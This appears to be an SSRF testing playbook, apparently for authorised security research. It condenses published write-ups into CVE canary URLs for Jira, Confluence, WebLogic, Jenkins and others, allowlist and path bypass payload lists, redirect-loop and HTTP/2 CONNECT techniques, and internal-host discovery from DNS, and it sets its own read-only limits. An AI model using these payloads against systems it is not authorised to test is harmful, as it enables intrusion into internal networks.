# 13 — Researchers' playbook (distilled from primary write-ups, read 2026-12)

## Assetnote / Shubs — blind SSRF chains (github.com/assetnote/blind-ssrf-chains)
- **SSRF canary (Frans Rosén's idea):** request an INTERNAL URL that itself makes an outbound request to your canary. A callback
  proves three things at once: the SSRF reaches the internal network, the internal software exists, and it can egress.
  Read-only canary endpoints from the README (GET, no state change):
  | software | canary / probe |
  |---|---|
  | Jira < 8.4.0 | `/plugins/servlet/gadgets/makeRequest?url=http://CANARY/` (CVE-2019-8451) |
  | Jira < 7.3.5, Confluence < 6.1.3, Bamboo/Bitbucket/Crowd/Fisheye | `/plugins/servlet/oauth/users/icon-uri?consumerUri=http://CANARY/` (CVE-2017-9506) |
  | Confluence (old) | `/rest/sharelinks/1.0/link?url=http://CANARY/` |
  | WebLogic | UDDI Explorer `/uddiexplorer/SearchPublicRegistries.jsp?operator=http://CANARY/…` (CVE-2014-4210) |
  | Solr | `shards=` parameter pointing at CANARY |
  | Hystrix dashboard | `/proxy.stream?origin=http://CANARY/` (CVE-2020-5412) |
  | Jenkins | CVE-2018-1000600 `apiUrl=` canary (GitHub plugin) |
  | Elasticsearch :9200 | probe `/_cluster/health` (status 200 = exists) — read-only |
  | Druid | `/status/selfDiscovered/status` — read-only |
  | Docker :2375 | `/version` — read-only (never `/containers/create`) |
  Everything else in the README (Redis/Memcache/FastCGI/Tomcat via gopher, Struts OGNL, JBoss WAR deploy, Jenkins
  checkScript, Shellshock, OpenTSDB) EXECUTES or WRITES → CHECKPOINT, describe only.
- **Find internal hosts from DNS:** public names whose CNAMEs point at INTERNAL load balancers (`internal-…elb.amazonaws.com`
  → 10.x) reveal internal services; the name hints the software (`es` → Elasticsearch). Recon's `dns.jsonl`/`unresolved.txt`
  and private-IP answers are your internal target list — no guessing, no sweeps.
- **Side channels when blind:** error text (e.g. "XmlException" = got a response vs "Unable to connect" = closed), status code
  (200 vs 500), size, timing. Calibrate on a known-open/known-closed pair first.

## Shubs (Searchlight Cyber, 2025; PortSwigger Top 10 2025 #3) — redirect loops make blind SSRF visible
Your canary serves a redirect CHAIN instead of one 302: `/start` → 302 `/redir?count=1` → each hop returns an increasing 3xx
(305, 306, 307, 308, 309, 310 …) pointing back to `/redir?count=N+1` → after ~10 hops a final 302 to the real target. In the
researched app (libcurl-based, unnamed vendor) long chains / unusual 3xx codes pushed the fetcher into an error path that
returned the FULL HTTP exchange, including the final target's body. Test it when a sink follows redirects but shows nothing:
vary hop count and codes, watch for a different error/verbose response. Final target = an internal page you are allowed to
read (never credential paths). Root cause unconfirmed by the author — treat as an experiment per target.

## Intigriti (blackbird-eu, 2024) — compact bypass lists
- Allowlist hostname tricks with your canary C and allowed host A: `.C` `@C` `A.C` `A@C` `Ax.C` `C#A` `C?A` `C#@A` `C?@A`
  `127.0.0.1.nip.io` `A.127.0.0.1.nip.io` `127.1` `localhost.me`.
- "Path only" sinks (app prefixes its own host): `//C` `\\C` `////C` `\\\\C` `http:C` `https:C` `/%00/C` `/%0A/C` `/%0D/C`
  `/%09/C` — the path becomes an authority.
- PDF generators: `<iframe src="http://localhost/">` or an XHR that `document.write`s the internal response into the PDF.
- Second-order SSRF: a stored host/URL used later by another internal service (multi-API backends) — test settings that
  name hosts (integrations, regions, "API base URL").
- DNS rebinding when the app resolves twice (check then fetch).

## flomb (2025, Top 10 #9) — HTTP/2 CONNECT
Front-ends that accept HTTP/2 `CONNECT` can tunnel to internal host:port (internal port reach without any URL parameter).
Test only with a CONNECT to your canary first; internal ports ≤5, evidence-based.

## James Kettle — routing SSRF (chapter 11) and the 2025 lesson: parser differentials (joernchen, Top 10 #10)
Every SSRF filter is two parsers (the checker and the fetcher). Identify both (language/library from the canary UA and
errors) and craft the input they disagree on.
